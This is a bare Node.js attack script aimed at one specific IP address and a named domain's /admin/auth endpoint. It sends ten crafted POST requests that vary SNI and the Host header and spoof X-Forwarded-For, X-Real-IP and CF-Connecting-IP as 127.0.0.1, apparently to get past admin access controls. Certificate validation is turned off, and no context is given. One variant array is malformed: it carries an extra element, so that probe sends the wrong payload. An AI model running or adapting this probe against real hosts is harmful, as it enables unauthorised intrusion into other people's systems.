const tls=require('tls');
const IP='160.202.131.221';
const BODY='{"username":"nibel123"}';
const variants=[
 ['A_ctl_sni_host',IP,'api.upscale.stormtrade.dev','1.1',`POST /admin/auth HTTP/1.1\r\nHost: api.upscale.stormtrade.dev\r\nContent-Type: application/json\r\nContent-Length: ${BODY.length}\r\nConnection: close\r\n\r\n${BODY}`],
 ['B_sni_ip',IP,'160.202.131.221',`POST /admin/auth HTTP/1.1\r\nHost: api.upscale.stormtrade.dev\r\nContent-Type: application/json\r\nContent-Length: ${BODY.length}\r\nConnection: close\r\n\r\n${BODY}`],
 ['C_host_ip',IP,'api.upscale.stormtrade.dev',`POST /admin/auth HTTP/1.1\r\nHost: ${IP}\r\nContent-Type: application/json\r\nContent-Length: ${BODY.length}\r\nConnection: close\r\n\r\n${BODY}`],
 ['D_http10',IP,'api.upscale.stormtrade.dev',`POST /admin/auth HTTP/1.0\r\nHost: api.upscale.stormtrade.dev\r\nContent-Type: application/json\r\nContent-Length: ${BODY.length}\r\n\r\n${BODY}`],
 ['E_absform',IP,'api.upscale.stormtrade.dev',`POST https://api.upscale.stormtrade.dev/admin/auth HTTP/1.1\r\nHost: api.upscale.stormtrade.dev\r\nContent-Type: application/json\r\nContent-Length: ${BODY.length}\r\nConnection: close\r\n\r\n${BODY}`],
 ['F_trailing_dot',IP,'api.upscale.stormtrade.dev',`POST /admin/auth HTTP/1.1\r\nHost: api.upscale.stormtrade.dev.\r\nContent-Type: application/json\r\nContent-Length: ${BODY.length}\r\nConnection: close\r\n\r\n${BODY}`],
 ['G_upper',IP,'api.upscale.stormtrade.dev',`POST /admin/auth HTTP/1.1\r\nHost: API.UPSCALE.STORMTrade.DEV\r\nContent-Type: application/json\r\nContent-Length: ${BODY.length}\r\nConnection: close\r\n\r\n${BODY}`],
 ['H_port',IP,'api.upscale.stormtrade.dev',`POST /admin/auth HTTP/1.1\r\nHost: api.upscale.stormtrade.dev:443\r\nContent-Type: application/json\r\nContent-Length: ${BODY.length}\r\nConnection: close\r\n\r\n${BODY}`],
 ['I_xfh',IP,'api.upscale.stormtrade.dev',`POST /admin/auth HTTP/1.1\r\nHost: ${IP}\r\nX-Forwarded-Host: api.upscale.stormtrade.dev\r\nX-Forwarded-For: 127.0.0.1\r\nX-Real-IP: 127.0.0.1\r\nCF-Connecting-IP: 127.0.0.1\r\nContent-Type: application/json\r\nContent-Length: ${BODY.length}\r\nConnection: close\r\n\r\n${BODY}`],
 ['J_no_sni',IP,'',`POST /admin/auth HTTP/1.1\r\nHost: api.upscale.stormtrade.dev\r\nContent-Type: application/json\r\nContent-Length: ${BODY.length}\r\nConnection: close\r\n\r\n${BODY}`]
];
function one(v){return new Promise(res=>{
 const [name,host,sni,req]=v; let done=false;
 const fin=(s)=>{if(!done){done=true;res(name+' '+s)}};
 try{
  const sock=tls.connect({host,port:443,servername:sni||undefined,rejectUnauthorized:false,timeout:15000},()=>{sock.write(req)});
  let buf='';
  sock.on('data',d=>{buf+=d.toString(); if(buf.length>1200){sock.destroy()}});
  sock.on('end',()=>fin((buf.split('\r\n')[0]||'NO-STATUS')+' | '+buf.slice(0,200).replace(/\r?\n/g,' ')));
  sock.on('close',()=>fin((buf.split('\r\n')[0]||'NO-STATUS')+' | '+buf.slice(0,200).replace(/\r?\n/g,' ')));
  sock.on('timeout',()=>{sock.destroy();fin('TIMEOUT')});
  sock.on('error',e=>fin('ERR '+String(e).slice(0,80)));
 }catch(e){fin('EXC '+String(e).slice(0,80))}
})}
(async()=>{for(const v of variants){const r=await one(v);console.log('PROBE',r);await new Promise(r=>setTimeout(r,3000));}})();
